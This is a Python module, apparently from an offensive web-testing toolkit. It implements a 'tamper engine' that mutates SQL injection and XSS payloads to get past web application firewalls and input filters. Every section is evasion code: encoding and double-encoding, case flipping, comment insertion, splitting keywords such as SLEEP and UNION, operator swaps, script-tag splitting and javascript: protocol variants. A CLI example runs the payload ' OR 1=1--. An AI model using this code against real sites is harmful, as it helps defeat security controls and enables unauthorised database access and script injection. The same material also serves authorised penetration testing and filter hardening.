"""
Tamper Engine — mutates payloads to bypass WAFs and input filters.

Every transform takes a payload string and returns a list of
variant strings (including the original as the first variant, unless
include_original=False).

Usage:
    from core.tamper_engine import all_variants, sql_tampers, xss_tampers
    variants = all_variants("' OR 1=1--")
"""

import re
from urllib.parse import quote


# =====================================================================
# 1. URL encoding family
# =====================================================================
def url_encode(payload: str) -> str:
    """Standard URL encode (all special chars)."""
    return quote(payload, safe="")


def url_encode_partial(payload: str) -> str:
    """Encode only quotes and semicolons — keep letters."""
    out = []
    for ch in payload:
        if ch in "'\";<>=":
            out.append(f"%{ord(ch):02x}")
        else:
            out.append(ch)
    return "".join(out)


def url_double_encode(payload: str) -> str:
    """Double URL encode — bypasses filters that decode once."""
    return quote(url_encode(payload), safe="")


# =====================================================================
# 2. Case / whitespace / comment family
# =====================================================================
def random_case(payload: str) -> str:
    """Alternate case on letters: SeLeCt."""
    out = []
    upper = True
    for ch in payload:
        if ch.isalpha():
            out.append(ch.upper() if upper else ch.lower())
            upper = not upper
        else:
            out.append(ch)
    return "".join(out)


def inline_comment(payload: str) -> str:
    """Insert /**/ between SQL keywords."""
    keywords = [
        "SELECT", "UNION", "FROM", "WHERE", "AND", "OR", "ORDER", "BY",
        "GROUP", "HAVING", "INSERT", "UPDATE", "DELETE", "DROP",
        "WAITFOR", "DELAY", "SLEEP", "BENCHMARK",
    ]
    out = payload
    for kw in keywords:
        out = re.sub(
            r"\b" + kw + r"\b",
            kw[0] + "/**/" + kw[1:],
            out,
            flags=re.IGNORECASE,
        )
    return out


def space_to_comment(payload: str) -> str:
    """Replace spaces with /**/."""
    return payload.replace(" ", "/**/")


def space_to_tab(payload: str) -> str:
    """Replace spaces with tab (%09)."""
    return payload.replace(" ", "\t")


def space_to_newline(payload: str) -> str:
    """Replace spaces with newline (%0a)."""
    return payload.replace(" ", "\n")


def space_to_plus(payload: str) -> str:
    """Replace spaces with + (URL query style)."""
    return payload.replace(" ", "+")


# =====================================================================
# 3. Comment terminator family
# =====================================================================
def comment_variants(payload: str) -> list:
    """Return variants with different SQL comment terminators."""
    variants = []
    # Replace trailing -- with each variant
    if "--" in payload:
        for ending in ["#", "/*", "-- -", "--+", "%23"]:
            variants.append(payload.replace("--", ending, 1))
    else:
        # no comment — append one
        for ending in ["--", "#", "/*", "-- -"]:
            variants.append(payload + ending)
    return variants


# =====================================================================
# 4. Keyword bypass family
# =====================================================================
def keyword_split(payload: str) -> str:
    """Split keywords with /**/: SEL/**/ECT."""
    keywords = [
        "SELECT", "UNION", "FROM", "WHERE", "AND", "OR",
        "WAITFOR", "DELAY", "SLEEP", "BENCHMARK",
        "EXTRACTVALUE", "UPDATEXML",
    ]
    out = payload
    for kw in keywords:
        out = re.sub(
            r"\b" + kw + r"\b",
            kw[:2] + "/**/" + kw[2:],
            out,
            flags=re.IGNORECASE,
        )
    return out


def keyword_encode(payload: str) -> str:
    """Percent-encode the first letter of each SQL keyword."""
    keywords = ["SELECT", "UNION", "FROM", "WHERE", "AND", "OR"]
    out = payload
    for kw in keywords:
        encoded = f"%{ord(kw[0]):02x}{kw[1:]}"
        out = re.sub(r"\b" + kw + r"\b", encoded, out, flags=re.IGNORECASE)
    return out


# =====================================================================
# 5. Operator bypass family
# =====================================================================
def equal_to_like(payload: str) -> str:
    """Replace = with LIKE."""
    return payload.replace("=", " LIKE ")


def equal_to_between(payload: str) -> str:
    """Replace '=' in numeric compares with BETWEEN."""
    return re.sub(r"(\d+)\s*=\s*(\d+)", r"\1 BETWEEN \2 AND \2", payload)


def equal_to_diamond(payload: str) -> str:
    """Replace = with <> for inequality (careful: only for !=)."""
    return payload.replace("!=", "<>")


# =====================================================================
# 6. Character-escape family
# =====================================================================
def hex_escape(payload: str) -> str:
    """Convert every char to \\xHH (MySQL style)."""
    return "".join(f"\\x{ord(c):02x}" for c in payload)


def unicode_escape(payload: str) -> str:
    """Convert quotes to \\u0027 / \\u0022 (JS/JSON style)."""
    return payload.replace("'", "\\u0027").replace('"', "\\u0022")


def html_entity_escape(payload: str) -> str:
    """Convert special chars to HTML entities."""
    return (
        payload
        .replace("&", "&amp;")
        .replace("<", "&lt;")
        .replace(">", "&gt;")
        .replace("'", "&#x27;")
        .replace('"', "&quot;")
    )


# =====================================================================
# 7. XSS-specific tampers
# =====================================================================
def xss_case(payload: str) -> str:
    """Case variation on tags: <ScRiPt>."""
    return re.sub(
        r"<(/?)(\w+)",
        lambda m: f"<{m.group(1)}{''.join(c.upper() if i % 2 else c.lower() for i, c in enumerate(m.group(2)))}",
        payload,
    )


def xss_tag_split(payload: str) -> str:
    """Split tag name with newline: <scr\\nipt>."""
    return re.sub(r"<script", "<scr\nipt", payload, flags=re.IGNORECASE)


def xss_protocol_variants(payload: str) -> list:
    """Try javascript: variants for href-based XSS."""
    variants = []
    if "javascript:" in payload.lower():
        for variant in [
            "JaVaScRiPt:",
            "java\tscript:",
            "java\nscript:",
            "&#106;avascript:",
        ]:
            variants.append(re.sub(r"javascript:", variant, payload, flags=re.IGNORECASE))
    return variants


# =====================================================================
# Preset bundles for common WAFs
# =====================================================================
SQL_TAMPERS = [
    ("url",          url_encode),
    ("url-partial",  url_encode_partial),
    ("url-double",   url_double_encode),
    ("random-case",  random_case),
    ("inline-comment", inline_comment),
    ("space-comment", space_to_comment),
    ("space-tab",    space_to_tab),
    ("space-newline", space_to_newline),
    ("keyword-split", keyword_split),
    ("keyword-encode", keyword_encode),
    ("equal-like",   equal_to_like),
    ("equal-between", equal_to_between),
    ("unicode",      unicode_escape),
    ("hex",          hex_escape),
]

XSS_TAMPERS = [
    ("url",          url_encode),
    ("random-case",  xss_case),
    ("tag-split",    xss_tag_split),
    ("html-entity",  html_entity_escape),
    ("unicode",      unicode_escape),
]


# =====================================================================
# Public API
# =====================================================================
def apply_tamper(payload: str, tamper_name: str) -> str:
    """Apply a single named tamper."""
    all_tampers = dict(SQL_TAMPERS) | dict(XSS_TAMPERS)
    fn = all_tampers.get(tamper_name)
    if fn is None:
        raise ValueError(f"unknown tamper: {tamper_name}")
    return fn(payload)


def sql_tampers(payload: str, include_original: bool = True) -> list:
    """Return list of (name, variant) tuples for a SQLi payload."""
    variants = []
    if include_original:
        variants.append(("original", payload))
    for name, fn in SQL_TAMPERS:
        try:
            v = fn(payload)
            if v != payload:
                variants.append((name, v))
        except Exception:
            pass
    # also try comment variants
    for v in comment_variants(payload):
        variants.append(("comment", v))
    return variants


def xss_tampers(payload: str, include_original: bool = True) -> list:
    """Return list of (name, variant) tuples for an XSS payload."""
    variants = []
    if include_original:
        variants.append(("original", payload))
    for name, fn in XSS_TAMPERS:
        try:
            v = fn(payload)
            if v != payload:
                variants.append((name, v))
        except Exception:
            pass
    return variants


def all_variants(payload: str, kind: str = "sql") -> list:
    """All tampers for the given kind ('sql' or 'xss')."""
    if kind == "sql":
        return sql_tampers(payload)
    elif kind == "xss":
        return xss_tampers(payload)
    else:
        raise ValueError(f"unknown kind: {kind}")


# =====================================================================
# CLI self-test
# =====================================================================
if __name__ == "__main__":
    import sys

    if len(sys.argv) < 2:
        print("usage: python -m core.tamper_engine \"<payload>\" [sql|xss]")
        print('example: python -m core.tamper_engine "\' OR 1=1--" sql')
        sys.exit(1)

    payload = sys.argv[1]
    kind = sys.argv[2] if len(sys.argv) >= 3 else "sql"

    print(f"Payload: {payload!r}")
    print(f"Kind: {kind}\n")

    variants = all_variants(payload, kind)
    for name, v in variants:
        print(f"  [{name:16s}]  {v}")
    print(f"\nTotal variants: {len(variants)}")